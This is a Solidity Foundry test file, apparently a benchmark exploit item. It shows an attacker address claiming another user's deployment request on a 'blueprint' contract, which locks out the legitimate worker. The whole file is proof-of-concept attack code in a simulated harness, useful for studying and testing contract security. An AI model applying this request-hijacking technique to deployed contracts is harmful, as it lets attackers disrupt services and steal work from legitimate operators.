// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L00_r1 is ExhibitHarness {
    address internal constant LEGIT_WORKER = address(0xBEEF);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant USER = address(0xCAFE);

    string internal constant PROPOSAL = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";
    string internal constant SERVER_URL = "https://example.com";

    function _createRequest(address user, bytes32 pid) internal returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, PROPOSAL, SERVER_URL);
    }

    function _submitData(bytes32 pid, bytes32 req) internal pure returns (bytes memory) {
        return abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")), pid, req
        );
    }

    function exploit() internal override {
        _attacker(ATTACKER);
        _victim(LEGIT_WORKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        vm.prank(LEGIT_WORKER);
        blueprint.setWorkerPublicKey(hex"010203");

        bytes32 pidA = bytes32(uint256(0x1234));
        bytes32 pidB = bytes32(uint256(0x5678));
        bytes32 reqA = _createRequest(USER, pidA);
        bytes32 reqB = _createRequest(USER, pidB);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("submitDeploymentRequest_worker", address(blueprint), _submitData(pidA, reqA));
        assertTrue(okBefore, "legit worker could not claim before attack");

        vm.prank(ATTACKER);
        bool attacked = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(attacked, "attacker claim failed");

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("submitDeploymentRequest_worker", address(blueprint), _submitData(pidB, reqB));
        assertFalse(okAfter, "legit worker still able to claim after attack");
    }
}
